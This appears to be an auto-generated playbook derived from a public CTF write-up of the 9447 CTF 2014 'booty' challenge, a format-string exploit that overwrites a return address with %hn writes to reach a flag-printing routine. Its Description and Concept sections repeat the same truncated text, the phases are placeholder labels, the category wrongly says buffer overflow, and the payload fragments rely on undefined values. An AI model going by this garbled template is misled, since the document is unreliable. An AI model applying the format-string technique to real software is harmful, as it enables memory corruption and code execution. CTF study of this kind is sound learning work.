# booty

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0A5AAEEC43042BA3`
> Repository: pwning/public-writeup
> Original path: 9447ctf2014/exploitation/booty/booty.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/9447ctf2014/exploitation/booty/booty.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 9447 CTF 2014
**Difficulty:** 

## Description

Exploitation: Booty The first look at the binary, we see that it is a turned based pirate fighting game where each player has multiple actions to choose from. Looking into the binary, we notice that once we reach level 9, we are greated with the message from the following print: We notice that there is a possible format string attack here. We also notice that there is a routine at 0x80487C0, which reads and prints the flag. Fortunately, we are asked for our name before the start of the game, so we can put in the payload.We note that when we win, we also get an address leak to the stack, which helps us in creating a payload. Beating the game. Therefore, we go ahead to figure out a way to beat the game. There are no obvious buffer overflows, but we notice that the way the enemy moves are determined is a time(0) seed and a call to rand(). Therefore, the way we beat the game is to play it fo

## Concept

Exploitation: Booty The first look at the binary, we see that it is a turned based pirate fighting game where each player has multiple actions to choose from. Looking into the binary, we notice that once we reach level 9, we are greated with the message from the following print: We notice that there is a possible format string attack here. We also notice that there is a routine at 0x80487C0, which reads and prints the flag. Fortunately, we are asked for our name before the start of the game, so we can put in the payload.We note that when we win, we also get an address leak to the stack, which helps us in creating a payload. Beating the game. Therefore, we go ahead to figure out a way to beat the game. There are no obvious buffer overflows, but we notice that the way the enemy moves are determined is a time(0) seed and a call to rand(). Therefore, the way we beat the game is to play it fo

## Objective

Reproduce the documented solution for booty and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
...
    level_info->level_number = 0;
    printf(":: HAIL THE NEW PIRATE KING, ");
    printf(level_info->user_name);
    printf("\n\n");
    printf("%p marks the spot of your treasure!", &arg);
    ...

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
giveflag = 0x80487C0
ownoffset = 30
payload = retaddr + '%0'+str((giveflag&0xffff)-4)+'d%'+str(ownoffset)+'$hn'

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
first_name = '%%%%' + '%0'+str((giveflag&0xffff)-4)+'d%'+str(ownoffset)+'$hn'

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
# 4 bytes
second_name = retaddr

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** retaddr + '%0'+str((giveflag&0xffff)-4)+'d%'+str(ownoffset)+'$hn'

## Source

- Repository: `pwning/public-writeup`
- Path: `9447ctf2014/exploitation/booty/booty.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/9447ctf2014/exploitation/booty/booty.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
